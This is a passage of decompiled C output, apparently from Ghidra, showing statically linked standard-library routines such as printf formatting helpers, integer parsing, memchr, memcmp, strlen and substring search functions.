  if (((int)uVar9 < 0) && ((uint)local_a0 != 0)) goto LAB_0040ba60;
  if ((uint)local_a0 != 0) {
    uVar23 = uVar23 & 0xfffeffff;
  }
  if ((uVar9 == 0) && (local_78 == (byte *)0x0)) {
    local_a0 = (ulong)uVar4;
    local_c0 = 0;
    uVar9 = uVar15;
  }
  else {
    local_c0 = (long)param_2 - (long)pbVar13;
    uVar19 = (local_78 == (byte *)0x0) + local_c0;
    if ((long)uVar19 < (long)(int)uVar9) {
      uVar19 = (long)(int)uVar9;
    }
    uVar21 = local_c0;
    if ((long)local_c0 <= (long)(int)uVar19) {
      uVar21 = uVar19;
    }
    uVar9 = (uint)uVar21;
    if ((int)(0x7fffffff - uVar4) < (int)uVar9) goto LAB_0040ba60;
    local_a0 = (ulong)(uVar9 + uVar4);
    param_2 = (char *)pbVar13;
  }
LAB_0040be40:
  iVar8 = (int)uVar20;
  uVar21 = local_a0;
  if ((int)(uint)local_a0 <= iVar8) {
    uVar21 = uVar20;
  }
  uVar19 = uVar21 & 0xffffffff;
  if (iVar22 < (int)uVar21) goto LAB_0040ba60;
  if ((uVar23 & 0x12000) == 0) {
    if ((int)(uint)local_a0 < iVar8) {
      FUN_00409be0(param_1,0x20,uVar19);
      bVar16 = *param_1;
    }
    else {
      bVar16 = *param_1;
    }
    if ((bVar16 & 0x20) == 0) {
LAB_0040c5bc:
      FUN_00410c60(local_b8,(long)(int)uVar4,param_1);
      goto LAB_0040c551;
    }
    if ((int)uVar9 <= (int)local_c0) goto switchD_0040c4e9_caseD_5;
LAB_0040bed5:
    FUN_00409be0(param_1,0x30,uVar9,local_c0 & 0xffffffff);
  }
  else {
    if ((*param_1 & 0x20) == 0) goto LAB_0040c5bc;
LAB_0040c551:
    if ((((uVar23 ^ 0x10000) & 0x12000) == 0) && ((int)(uint)local_a0 < iVar8)) {
      FUN_00409be0(param_1,0x30,uVar21 & 0xffffffff);
    }
    if ((int)local_c0 < (int)uVar9) goto LAB_0040bed5;
  }
  uVar19 = uVar21 & 0xffffffff;
  if ((*param_1 & 0x20) == 0) {
    FUN_00410c60(param_2,local_c0,param_1);
  }
  if ((((uVar23 ^ 0x2000) & 0x12000) == 0) && ((int)(uint)local_a0 < iVar8)) {
    FUN_00409be0(param_1,0x20,uVar19,local_a0);
  }
switchD_0040c4e9_caseD_5:
  param_2 = (char *)pbVar12;
  goto LAB_0040b6d4;
LAB_0040b92d:
  puVar5 = (undefined4 *)FUN_00402840();
  *puVar5 = 0x16;
  goto LAB_0040b938;
  while (lVar18 = lVar18 + 1, lVar18 != 10) {
LAB_0040c88e:
    if (*(int *)(param_5 + lVar18 * 4) != 0) goto LAB_0040b92d;
  }
LAB_0040bdea:
  iVar24 = 1;
LAB_0040b93e:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return iVar24;
  }
  FUN_004027a0();
}

// ---- FUN_0040c910 @ 0040c910 ----

undefined4 FUN_0040c910(uint *param_1,undefined8 param_2,undefined8 *param_3)

{
  uint uVar1;
  long lVar2;
  int iVar3;
  undefined4 uVar4;
  int iVar5;
  long in_FS_OFFSET;
  undefined8 local_180;
  undefined8 uStack_178;
  undefined8 local_170;
  undefined1 local_168 [16];
  undefined1 local_158 [16];
  undefined8 local_148;
  undefined1 local_138 [160];
  undefined1 local_98 [88];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  local_148 = 0;
  local_168 = (undefined1  [16])0x0;
  local_158 = (undefined1  [16])0x0;
  local_180 = *param_3;
  uStack_178 = param_3[1];
  local_170 = param_3[2];
  iVar3 = FUN_0040b680(0,param_2,&local_180,local_138,local_168);
  if (iVar3 < 0) {
    uVar4 = 0xffffffff;
    goto LAB_0040ca28;
  }
  iVar3 = 0;
  if (-1 < (int)param_1[0x23]) {
    iVar3 = FUN_004108b0(param_1);
  }
  uVar1 = *param_1;
  *param_1 = uVar1 & 0xffffffdf;
  if (*(long *)(param_1 + 0x18) == 0) {
    lVar2 = *(long *)(param_1 + 0x16);
    param_1[0x18] = 0x50;
    param_1[0x19] = 0;
    param_1[0xe] = 0;
    param_1[0xf] = 0;
    uVar4 = 0xffffffff;
    *(undefined1 **)(param_1 + 0x16) = local_98;
    *(undefined1 (*) [16])(param_1 + 8) = (undefined1  [16])0x0;
    iVar5 = FUN_00410b90(param_1);
    if (iVar5 == 0) {
      uVar4 = FUN_0040b680(param_1,param_2,&local_180,local_138,local_168);
    }
    if (lVar2 != 0) {
      (**(code **)(param_1 + 0x12))(param_1,0,0);
      *(long *)(param_1 + 0x16) = lVar2;
      param_1[0x18] = 0;
      param_1[0x19] = 0;
      param_1[0xe] = 0;
      param_1[0xf] = 0;
      if (*(long *)(param_1 + 10) == 0) {
        uVar4 = 0xffffffff;
      }
      *(undefined1 (*) [16])(param_1 + 8) = (undefined1  [16])0x0;
    }
  }
  else {
    if (*(long *)(param_1 + 8) == 0) {
      uVar4 = 0xffffffff;
      iVar5 = FUN_00410b90(param_1);
      if (iVar5 != 0) goto LAB_0040ca07;
    }
    uVar4 = FUN_0040b680(param_1,param_2,&local_180,local_138,local_168);
  }
LAB_0040ca07:
  if ((*param_1 & 0x20) != 0) {
    uVar4 = 0xffffffff;
  }
  *param_1 = *param_1 | uVar1 & 0x20;
  if (iVar3 != 0) {
    FUN_00410970(param_1);
  }
LAB_0040ca28:
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return uVar4;
}

// ---- FUN_0040cc10 @ 0040cc10 ----

void FUN_0040cc10(undefined1 *param_1,long param_2,undefined8 param_3,undefined8 param_4)

{
  long lVar1;
  undefined8 *puVar2;
  long in_FS_OFFSET;
  undefined1 *local_118;
  long local_110;
  undefined8 local_108 [9];
  undefined1 *local_c0;
  undefined1 *local_b0;
  undefined8 local_7c;
  undefined1 **local_70;
  undefined1 local_12;
  undefined1 local_11;
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  local_118 = &local_11;
  if (param_2 != 0) {
    local_118 = param_1;
  }
  local_110 = param_2 - (ulong)(param_2 != 0);
  *local_118 = 0;
  puVar2 = local_108;
  for (lVar1 = 0x1d; lVar1 != 0; lVar1 = lVar1 + -1) {
    *puVar2 = 0;
    puVar2 = puVar2 + 1;
  }
  local_c0 = &LAB_0040cb40;
  local_b0 = &local_12;
  local_7c = DAT_00413f40;
  local_70 = &local_118;
  FUN_0040c910(local_108,param_3,param_4);
  if (local_10 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  FUN_004027a0();
}

// ---- FUN_0040ccc0 @ 0040ccc0 ----

int FUN_0040ccc0(char *param_1)

{
  char *pcVar1;
  char cVar2;
  bool bVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  
  for (; (cVar2 = *param_1, (int)cVar2 - 9U < 5 || (cVar2 == ' ')); param_1 = param_1 + 1) {
  }
  if (cVar2 == '+') {
    iVar4 = (int)param_1[1];
    if (9 < iVar4 - 0x30U) {
      return 0;
    }
    param_1 = param_1 + 1;
    bVar3 = false;
  }
  else if (cVar2 == '-') {
    iVar4 = (int)param_1[1];
    if (9 < iVar4 - 0x30U) {
      return 0;
    }
    param_1 = param_1 + 1;
    bVar3 = true;
  }
  else {
    iVar4 = (int)*param_1;
    bVar3 = false;
    if (9 < iVar4 - 0x30U) {
      return 0;
    }
  }
  iVar7 = 0;
  do {
    iVar6 = iVar7;
    pcVar1 = param_1 + 1;
    param_1 = param_1 + 1;
    iVar5 = (int)(char)((char)iVar4 + -0x30);
    iVar7 = iVar6 * 10 - iVar5;
    iVar4 = (int)*pcVar1;
  } while ((int)*pcVar1 - 0x30U < 10);
  if (!bVar3) {
    iVar7 = iVar5 + iVar6 * -10;
  }
  return iVar7;
}

// ---- FUN_0040cdc0 @ 0040cdc0 ----

long FUN_0040cdc0(char *param_1)

{
  char *pcVar1;
  char cVar2;
  bool bVar3;
  int iVar4;
  long lVar5;
  long lVar6;
  long lVar7;
  
  for (; (cVar2 = *param_1, (int)cVar2 - 9U < 5 || (cVar2 == ' ')); param_1 = param_1 + 1) {
  }
  if (cVar2 == '+') {
    iVar4 = (int)param_1[1];
    if (9 < iVar4 - 0x30U) {
      return 0;
    }
    param_1 = param_1 + 1;
    bVar3 = false;
  }
  else if (cVar2 == '-') {
    iVar4 = (int)param_1[1];
    if (9 < iVar4 - 0x30U) {
      return 0;
    }
    param_1 = param_1 + 1;
    bVar3 = true;
  }
  else {
    iVar4 = (int)*param_1;
    bVar3 = false;
    if (9 < iVar4 - 0x30U) {
      return 0;
    }
  }
  lVar7 = 0;
  do {
    lVar6 = lVar7;
    pcVar1 = param_1 + 1;
    param_1 = param_1 + 1;
    lVar5 = (long)(char)((char)iVar4 + -0x30);
    lVar7 = lVar6 * 10 - lVar5;
    iVar4 = (int)*pcVar1;
  } while ((int)*pcVar1 - 0x30U < 10);
  if (!bVar3) {
    lVar7 = lVar5 + lVar6 * -10;
  }
  return lVar7;
}

// ---- FUN_0040ced0 @ 0040ced0 ----

void FUN_0040ced0(void)

{
  FUN_00411280();
  return;
}

// ---- FUN_0040cef0 @ 0040cef0 ----

undefined8 FUN_0040cef0(long param_1,long *param_2,undefined4 param_3)

{
  undefined8 uVar1;
  long in_FS_OFFSET;
  undefined1 local_118 [8];
  long local_110;
  undefined8 uStack_108;
  long local_c0;
  long local_50;
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  uStack_108 = DAT_00413f40;
  local_110 = param_1;
  local_c0 = param_1;
  FUN_0040f4c0(local_118,0);
  uVar1 = FUN_0040ed40(local_118,param_3,1,0xffffffffffffffff);
  if (param_2 != (long *)0x0) {
    *param_2 = param_1 + (local_110 - local_c0) + local_50;
  }
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar1;
  }
  FUN_004027a0();
}

// ---- FUN_0040cfb0 @ 0040cfb0 ----

undefined8 FUN_0040cfb0(long param_1,long *param_2,undefined4 param_3)

{
  undefined8 uVar1;
  long in_FS_OFFSET;
  undefined1 local_118 [8];
  long local_110;
  undefined8 uStack_108;
  long local_c0;
  long local_50;
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  uStack_108 = DAT_00413f40;
  local_110 = param_1;
  local_c0 = param_1;
  FUN_0040f4c0(local_118,0);
  uVar1 = FUN_0040ed40(local_118,param_3,1,0xffffffffffffffff);
  if (param_2 != (long *)0x0) {
    *param_2 = param_1 + (local_110 - local_c0) + local_50;
  }
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar1;
  }
  FUN_004027a0();
}

// ---- FUN_0040d080 @ 0040d080 ----

ulong * FUN_0040d080(ulong *param_1,byte param_2,ulong param_3)

{
  uint uVar1;
  ulong uVar2;
  
  uVar1 = (uint)param_2;
  uVar2 = (ulong)param_1 & 7;
  while (uVar2 != 0) {
    if (param_3 == 0) {
      return (ulong *)0x0;
    }
    if ((byte)*param_1 == uVar1) goto LAB_0040d0c7;
    param_1 = (ulong *)((long)param_1 + 1);
    param_3 = param_3 - 1;
    uVar2 = (ulong)param_1 & 7;
  }
  if (param_3 != 0) {
LAB_0040d0c7:
    if ((byte)*param_1 == uVar1) goto LAB_0040d180;
    if (param_3 < 8) goto LAB_0040d180;
    do {
      uVar2 = *param_1 ^ (long)(int)uVar1 * 0x101010101010101;
      if ((~uVar2 & uVar2 + 0xfefefefefefefeff & 0x8080808080808080) != 0) goto LAB_0040d180;
      param_3 = param_3 - 8;
      param_1 = param_1 + 1;
    } while (7 < param_3);
    for (; param_3 != 0; param_3 = param_3 - 1) {
LAB_0040d180:
      if ((byte)*param_1 == uVar1) {
        return param_1;
      }
      param_1 = (ulong *)((long)param_1 + 1);
    }
  }
  return (ulong *)0x0;
}

// ---- FUN_0040d1c0 @ 0040d1c0 ----

int FUN_0040d1c0(byte *param_1,byte *param_2,long param_3)

{
  if (param_3 != 0) {
    do {
      if (*param_1 != *param_2) {
        return (uint)*param_1 - (uint)*param_2;
      }
      param_1 = param_1 + 1;
      param_2 = param_2 + 1;
      param_3 = param_3 + -1;
    } while (param_3 != 0);
  }
  return 0;
}

// ---- FUN_0040d240 @ 0040d240 ----

long FUN_0040d240(long param_1,long param_2,long param_3,ulong param_4)

{
  byte bVar1;
  int iVar2;
  ulong uVar3;
  long lVar4;
  ulong uVar5;
  ulong uVar6;
  ulong uVar7;
  long lVar8;
  long lVar9;
  ulong uVar10;
  ulong uVar11;
  long in_FS_OFFSET;
  undefined1 local_868 [16];
  undefined1 local_858 [16];
  ulong auStack_848 [257];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  uVar3 = 0;
  local_868 = (undefined1  [16])0x0;
  local_858 = (undefined1  [16])0x0;
  if (param_4 == 0) {
LAB_0040d5ab:
    uVar3 = 0;
    lVar9 = 1;
    uVar5 = 0xffffffffffffffff;
  }
  else {
    do {
      bVar1 = *(byte *)(param_3 + uVar3);
      uVar3 = uVar3 + 1;
      auStack_848[bVar1] = uVar3;
      *(ulong *)(local_868 + (ulong)(bVar1 >> 6) * 8) =
           *(ulong *)(local_868 + (ulong)(bVar1 >> 6) * 8) | 1L << (bVar1 & 0x3f);
    } while (uVar3 != param_4);
    if (param_4 == 1) goto LAB_0040d5ab;
    lVar9 = 1;
    lVar4 = 1;
    uVar3 = 1;
    uVar5 = 0xffffffffffffffff;
    uVar7 = 0;
    do {
      while( true ) {
        bVar1 = *(byte *)(param_3 + uVar5 + lVar4);
        if (bVar1 == *(byte *)(param_3 + uVar3)) break;
        if (*(byte *)(param_3 + uVar3) < bVar1) {
          lVar9 = uVar3 - uVar5;
          uVar7 = uVar5;
          uVar11 = uVar3;
        }
        else {
          lVar9 = 1;
          uVar11 = uVar7 + 1;
        }
LAB_0040d32f:
        lVar4 = 1;
        uVar3 = uVar11 + 1;
        uVar5 = uVar7;
        uVar7 = uVar11;
        if (param_4 <= uVar3) goto LAB_0040d360;
      }
      if (lVar4 == lVar9) {
        uVar11 = uVar7 + lVar4;
        uVar7 = uVar5;
        goto LAB_0040d32f;
      }
      lVar4 = lVar4 + 1;
      uVar3 = uVar7 + lVar4;
    } while (uVar3 < param_4);
LAB_0040d360:
    lVar4 = 1;
    lVar8 = 1;
    uVar11 = 0xffffffffffffffff;
    uVar3 = 1;
    uVar7 = 0;
    do {
      while( true ) {
        bVar1 = *(byte *)(param_3 + lVar8 + uVar11);
        if (*(byte *)(param_3 + uVar3) == bVar1) break;
        if (bVar1 < *(byte *)(param_3 + uVar3)) {
          lVar4 = uVar3 - uVar11;
          uVar10 = uVar3;
        }
        else {
          lVar4 = 1;
          uVar10 = uVar7 + 1;
          uVar11 = uVar7;
        }
LAB_0040d397:
        lVar8 = 1;
        uVar3 = uVar10 + 1;
        uVar7 = uVar10;
        if (param_4 <= uVar3) goto LAB_0040d3c9;
      }
      if (lVar4 == lVar8) {
        uVar10 = uVar7 + lVar4;
        goto LAB_0040d397;
      }
      lVar8 = lVar8 + 1;
      uVar3 = lVar8 + uVar7;
    } while (uVar3 < param_4);
LAB_0040d3c9:
    uVar3 = uVar5 + 1;
    uVar7 = uVar11 + 1;
    if (uVar3 < uVar11 + 1) goto LAB_0040d3da;
  }
  uVar7 = uVar3;
  uVar11 = uVar5;
  lVar4 = lVar9;
LAB_0040d3da:
  iVar2 = FUN_0040d1c0(param_3,param_3 + lVar4,uVar7);
  uVar3 = param_4 - lVar4;
  if (iVar2 != 0) {
    uVar5 = (param_4 - 1) - uVar11;
    if (uVar5 < uVar11) {
      uVar5 = uVar11;
    }
    uVar3 = 0;
    lVar4 = uVar5 + 1;
  }
  if (param_4 <= (ulong)(param_2 - param_1)) {
    uVar5 = 0;
    do {
      while (bVar1 = *(byte *)(param_1 + (param_4 - 1)),
            (*(ulong *)(local_868 + (ulong)(bVar1 >> 6) * 8) >> ((ulong)bVar1 & 0x3f) & 1) != 0) {
        uVar10 = param_4 - auStack_848[bVar1];
        if (uVar10 == 0) {
          uVar10 = uVar7;
          if (uVar7 <= uVar5) {
            uVar10 = uVar5;
          }
          uVar6 = uVar7;
          if (uVar10 < param_4) {
            do {
              if (*(char *)(param_3 + uVar10) != *(char *)(param_1 + uVar10)) {
                if (uVar10 < param_4) {
                  uVar5 = 0;
                  param_1 = param_1 + (uVar10 - uVar11);
                  goto LAB_0040d461;
                }
                break;
              }
              uVar10 = uVar10 + 1;
            } while (param_4 != uVar10);
          }
          do {
            if (uVar6 <= uVar5) goto LAB_0040d49c;
            uVar6 = uVar6 - 1;
          } while (*(char *)(param_3 + uVar6) == *(char *)(param_1 + uVar6));
          param_1 = param_1 + lVar4;
          uVar5 = uVar3;
        }
        else {
          if (uVar10 < uVar5) {
            uVar10 = uVar5;
          }
          param_1 = param_1 + uVar10;
          uVar5 = 0;
        }
LAB_0040d461:
        if ((ulong)(param_2 - param_1) < param_4) goto LAB_0040d49a;
      }
      param_1 = param_1 + param_4;
      uVar5 = 0;
    } while (param_4 <= (ulong)(param_2 - param_1));
  }
LAB_0040d49a:
  param_1 = 0;
LAB_0040d49c:
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return param_1;
}

// ---- FUN_0040d5e0 @ 0040d5e0 ----

uint * FUN_0040d5e0(uint *param_1,ulong param_2,uint *param_3,ulong param_4)

{
  byte bVar1;
  ushort uVar2;
  uint *puVar3;
  ushort uVar4;
  uint uVar5;
  ushort uVar6;
  uint uVar7;
  ushort *puVar8;
  uint *puVar9;
  byte *pbVar10;
  uint uVar11;
  
  if (param_4 == 0) {
    return param_1;
  }
  if (param_2 < param_4) {
    return (uint *)0x0;
  }
  puVar3 = (uint *)FUN_0040d080(param_1,(byte)*param_3);
  if ((puVar3 != (uint *)0x0) && (param_4 != 1)) {
    param_2 = param_2 - ((long)puVar3 - (long)param_1);
    if (param_4 <= param_2) {
      if (param_4 == 2) {
        puVar8 = (ushort *)((long)puVar3 + 2);
        uVar6 = (ushort)*param_3 << 8 | (ushort)*param_3 >> 8;
        uVar4 = (ushort)*puVar3 << 8 | (ushort)*puVar3 >> 8;
        if (param_2 != 2) {
          do {
            if (uVar6 == uVar4) goto LAB_0040d6d6;
            uVar2 = *puVar8;
            puVar8 = (ushort *)((long)puVar8 + 1);
            uVar4 = uVar4 << 8 | (ushort)(byte)uVar2;
          } while (puVar8 != (ushort *)(param_2 + (long)puVar3));
        }
        if (uVar4 == uVar6) {
LAB_0040d6d6:
          return (uint *)(puVar8 + -1);
        }
      }
      else if (param_4 == 3) {
        pbVar10 = (byte *)((long)puVar3 + 3);
        uVar7 = (uint)(byte)*param_3 << 0x18 | (uint)*(byte *)((long)param_3 + 1) << 0x10 |
                (uint)*(byte *)((long)param_3 + 2) << 8;
        uVar5 = (uint)(byte)*puVar3 << 0x18 | (uint)*(byte *)((long)puVar3 + 1) << 0x10 |
                (uint)*(byte *)((long)puVar3 + 2) << 8;
        if (param_2 != 3) {
          do {
            if (uVar7 == uVar5) goto LAB_0040d796;
            bVar1 = *pbVar10;
            pbVar10 = pbVar10 + 1;
            uVar5 = (uVar5 | bVar1) << 8;
          } while (pbVar10 != (byte *)(param_2 + (long)puVar3));
        }
        if (uVar7 == uVar5) {
LAB_0040d796:
          return (uint *)(pbVar10 + -3);
        }
      }
      else {
        if (param_4 != 4) {
          puVar3 = (uint *)FUN_0040d240(puVar3,(byte *)(param_2 + (long)puVar3),param_3);
          return puVar3;
        }
        uVar5 = *param_3;
        uVar7 = *puVar3;
        puVar9 = puVar3 + 1;
        uVar11 = uVar5 >> 0x18 | (uVar5 & 0xff0000) >> 8 | (uVar5 & 0xff00) << 8 | uVar5 << 0x18;
        uVar5 = uVar7 >> 0x18 | (uVar7 & 0xff0000) >> 8 | (uVar7 & 0xff00) << 8 | uVar7 << 0x18;
        if (param_2 != 4) {
          do {
            if (uVar11 == uVar5) goto LAB_0040d71a;
            uVar7 = *puVar9;
            puVar9 = (uint *)((long)puVar9 + 1);
            uVar5 = uVar5 << 8 | (uint)(byte)uVar7;
          } while (puVar9 != (uint *)(param_2 + (long)puVar3));
        }
        if (uVar11 == uVar5) {
LAB_0040d71a:
          return puVar9 + -1;
        }
      }
    }
    puVar3 = (uint *)0x0;
  }
  return puVar3;
}

// ---- FUN_0040d7b0 @ 0040d7b0 ----

char * FUN_0040d7b0(char *param_1,undefined8 param_2)

{
  char cVar1;
  int iVar2;
  undefined8 uVar3;
  
  uVar3 = FUN_0040da80(param_2);
  cVar1 = *param_1;
  while( true ) {
    if (cVar1 == '\0') {
      return (char *)0x0;
    }
    iVar2 = FUN_0040db10(param_1,param_2,uVar3);
    if (iVar2 == 0) break;
    param_1 = param_1 + 1;
    cVar1 = *param_1;
  }
  return param_1;
}

// ---- FUN_0040d820 @ 0040d820 ----

char * FUN_0040d820(undefined8 param_1,char param_2)

{
  char *pcVar1;
  
  pcVar1 = (char *)FUN_0040d880();
  if (*pcVar1 != param_2) {
    pcVar1 = (char *)0x0;
  }
  return pcVar1;
}

// ---- FUN_0040d880 @ 0040d880 ----

ulong * FUN_0040d880(ulong *param_1,uint param_2)

{
  ulong uVar1;
  byte bVar2;
  ulong *puVar3;
  ulong uVar4;
  
  param_2 = param_2 & 0xff;
  if (param_2 == 0) {
    puVar3 = (ulong *)FUN_0040d998();
    return puVar3;
  }
  while( true ) {
    if (((ulong)param_1 & 7) == 0) {
      uVar1 = *param_1;
      uVar4 = (long)(int)param_2 * 0x101010101010101 ^ uVar1;
      if (((uVar1 + 0xfefefefefefefeff & ~uVar1 | uVar4 + 0xfefefefefefefeff & ~uVar4) &
          0x8080808080808080) != 0) goto LAB_0040d988;
      do {
        uVar1 = param_1[1];
        param_1 = param_1 + 1;
        uVar4 = uVar1 ^ (long)(int)param_2 * 0x101010101010101;
      } while (((uVar1 + 0xfefefefefefefeff & ~uVar1 | ~uVar4 & uVar4 + 0xfefefefefefefeff) &
               0x8080808080808080) == 0);
      bVar2 = (byte)*param_1;
      while ((bVar2 != 0 && (bVar2 != param_2))) {
        param_1 = (ulong *)((long)param_1 + 1);
LAB_0040d988:
        bVar2 = (byte)*param_1;
      }
      return param_1;
    }
    if ((byte)*param_1 == 0) break;
    if ((byte)*param_1 == param_2) {
      return param_1;
    }
    param_1 = (ulong *)((long)param_1 + 1);
  }
  return param_1;
}

// ---- FUN_0040d998 @ 0040d998 ----

long FUN_0040d998(long param_1)

{
  long lVar1;
  
  lVar1 = FUN_0040da80();
  return param_1 + lVar1;
}

// ---- FUN_0040d9c0 @ 0040d9c0 ----

int FUN_0040d9c0(byte *param_1,byte *param_2)

{
  long lVar1;
  uint uVar2;
  byte bVar3;
  
  bVar3 = *param_1;
  uVar2 = (uint)*param_2;
  lVar1 = 0;
  if (bVar3 == *param_2) {
    do {
      if (bVar3 == 0) {
        return -uVar2;
      }
      bVar3 = param_1[lVar1 + 1];
      lVar1 = lVar1 + 1;
      uVar2 = (uint)param_2[lVar1];
    } while (bVar3 == param_2[lVar1]);
  }
  return bVar3 - uVar2;
}

// ---- FUN_0040da10 @ 0040da10 ----

undefined8 FUN_0040da10(undefined8 param_1)

{
  FUN_00411860();
  return param_1;
}

// ---- FUN_0040da30 @ 0040da30 ----

undefined8 FUN_0040da30(undefined8 param_1)

{
  long lVar1;
  long lVar2;
  undefined8 uVar3;
  
  lVar1 = FUN_0040da80();
  lVar2 = thunk_FUN_00404190(lVar1 + 1);
  if (lVar2 != 0) {
    uVar3 = FUN_0040e220(lVar2,param_1,lVar1 + 1);
    return uVar3;
  }
  return 0;
}

// ---- FUN_0040da80 @ 0040da80 ----

long FUN_0040da80(ulong *param_1)

{
  ulong *puVar1;
  ulong *puVar2;
  ulong uVar3;
  
  uVar3 = (ulong)param_1 & 7;
  puVar2 = param_1;
  while( true ) {
    if (uVar3 == 0) {
      uVar3 = ~*puVar2 & *puVar2 + 0xfefefefefefefeff;
      while ((uVar3 & 0x8080808080808080) == 0) {
        puVar1 = puVar2 + 1;
        puVar2 = puVar2 + 1;
        uVar3 = ~*puVar1 & *puVar1 + 0xfefefefefefefeff;
      }
      for (; (char)*puVar2 != '\0'; puVar2 = (ulong *)((long)puVar2 + 1)) {
      }
      return (long)puVar2 - (long)param_1;
    }
    if ((char)*puVar2 == '\0') break;
    puVar2 = (ulong *)((long)puVar2 + 1);
    uVar3 = (ulong)puVar2 & 7;
  }
  return (long)puVar2 - (long)param_1;
}

// ---- FUN_0040db10 @ 0040db10 ----

int FUN_0040db10(char *param_1,char *param_2,long param_3)

{
  char *pcVar1;
  char cVar2;
  int iVar3;
  int iVar4;
  
  if (param_3 == 0) {
    return 0;
  }
  cVar2 = *param_1;
  if (cVar2 != '\0') {
    pcVar1 = param_1 + param_3 + -1;
    do {
      if ((param_1 == pcVar1) || (*param_2 == '\0')) {
LAB_0040db7c:
        cVar2 = *param_1;
        break;
      }
      if (*param_2 != cVar2) {
        iVar3 = FUN_0040ea00(cVar2);
        iVar4 = FUN_0040ea00(*param_2);
        if (iVar3 != iVar4) goto LAB_0040db7c;
      }
      cVar2 = param_1[1];
      param_1 = param_1 + 1;
      param_2 = param_2 + 1;
    } while (cVar2 != '\0');
  }
  iVar3 = FUN_0040ea00(cVar2);
  iVar4 = FUN_0040ea00(*param_2);
  return iVar3 - iVar4;
}

// ---- FUN_0040dbb0 @ 0040dbb0 ----

int FUN_0040dbb0(byte *param_1,byte *param_2,long param_3)

{
  byte *pbVar1;
  byte bVar2;
  byte bVar3;
  int iVar4;
  
  iVar4 = 0;
  if (param_3 != 0) {
    bVar2 = *param_1;
    pbVar1 = param_2 + param_3 + -1;
    if (bVar2 == 0) {
      return -(uint)*param_2;
    }
    while( true ) {
      bVar3 = *param_2;
      if ((bVar3 == 0 || bVar3 != bVar2) || (param_2 == pbVar1)) break;
      bVar2 = param_1[1];
      param_1 = param_1 + 1;
      if (bVar2 == 0) {
        return -(uint)param_2[1];
      }
      param_2 = param_2 + 1;
    }
    iVar4 = (uint)bVar2 - (uint)bVar3;
  }
  return iVar4;
}

// ---- FUN_0040dc20 @ 0040dc20 ----

long FUN_0040dc20(long param_1,long param_2)

{
  long lVar1;
  long lVar2;
  
  lVar1 = FUN_0040d080(param_1,0,param_2);
  lVar2 = lVar1 - param_1;
  if (lVar1 == 0) {
    lVar2 = param_2;
  }
  return lVar2;
}

// ---- FUN_0040dc50 @ 0040dc50 ----

void FUN_0040dc50(undefined8 param_1,undefined4 param_2)

{
  long lVar1;
  
  lVar1 = FUN_0040da80();
  FUN_00411820(param_1,param_2,lVar1 + 1);
  return;
}

// ---- FUN_0040dc80 @ 0040dc80 ----

long FUN_0040dc80(long param_1,byte *param_2)

{
  byte bVar1;
  int iVar2;
  ulong uVar3;
  ulong uVar4;
  ulong uVar5;
  byte bVar6;
  ulong uVar7;
  ulong uVar8;
  long lVar9;
  ulong uVar10;
  long lVar11;
  long in_FS_OFFSET;
  ulong local_890;
  long local_888;
  ulong local_878;
  undefined1 local_868 [16];
  undefined1 local_858 [16];
  ulong auStack_848 [257];
  long local_40;
  
  uVar10 = 0;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  uVar5 = (ulong)*param_2;
  local_868 = (undefined1  [16])0x0;
  local_858 = (undefined1  [16])0x0;
  uVar3 = uVar5;
  if (*param_2 != 0) {
    do {
      if (*(char *)(param_1 + uVar10) == '\0') {
LAB_0040dd35:
        lVar11 = 0;
LAB_0040dd38:
        if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
          FUN_004027a0();
        }
        return lVar11;
      }
      uVar10 = uVar10 + 1;
      bVar6 = (byte)uVar3;
      auStack_848[uVar3] = uVar10;
      uVar4 = uVar3 >> 6;
      bVar1 = param_2[uVar10];
      uVar3 = (ulong)bVar1;
      *(ulong *)(local_868 + uVar4 * 8) = *(ulong *)(local_868 + uVar4 * 8) | 1L << (bVar6 & 0x3f);
    } while (bVar1 != 0);
    if (uVar10 != 1) {
      lVar9 = 1;
      lVar11 = 1;
      uVar4 = 0;
      uVar8 = 0xffffffffffffffff;
      uVar3 = 1;
      uVar7 = uVar5;
      do {
        if (param_2[uVar3] == (byte)uVar7) {
          if (lVar11 == lVar9) {
            uVar3 = uVar4 + lVar11;
            uVar4 = uVar8;
            goto LAB_0040dda4;
          }
          lVar11 = lVar11 + 1;
          uVar7 = uVar4 + lVar11;
          uVar3 = uVar4;
        }
        else {
          if (param_2[uVar3] < (byte)uVar7) {
            lVar9 = uVar3 - uVar8;
            uVar4 = uVar8;
          }
          else {
            lVar9 = 1;
            uVar3 = uVar4 + 1;
          }
LAB_0040dda4:
          lVar11 = 1;
          uVar7 = uVar3 + 1;
          uVar8 = uVar4;
        }
        uVar4 = uVar3;
        uVar3 = uVar7;
        if (uVar10 <= uVar3) goto LAB_0040ddd1;
        uVar7 = (ulong)param_2[lVar11 + uVar8];
      } while( true );
    }
  }
  uVar5 = 0;
  lVar9 = 1;
  uVar8 = 0xffffffffffffffff;
LAB_0040e09b:
  uVar3 = uVar5;
  local_888 = lVar9;
  local_878 = uVar8;
LAB_0040de6e:
  iVar2 = FUN_0040d1c0(param_2,param_2 + local_888,uVar3);
  local_890 = uVar10 - local_888;
  if (iVar2 != 0) {
    local_890 = 0;
    uVar5 = (uVar10 - 1) - local_878;
    if (uVar5 < local_878) {
      uVar5 = local_878;
    }
    local_888 = uVar5 + 1;
  }
  uVar5 = 0;
  lVar11 = param_1;
LAB_0040deb0:
  do {
    uVar4 = param_1 - lVar11;
    lVar9 = param_1;
    while( true ) {
      param_1 = lVar9;
      if (uVar4 < uVar10) {
        param_1 = FUN_0040d080(lVar9,0,uVar10 | 0x3f);
        if (param_1 == 0) {
          param_1 = lVar9 + (uVar10 | 0x3f);
        }
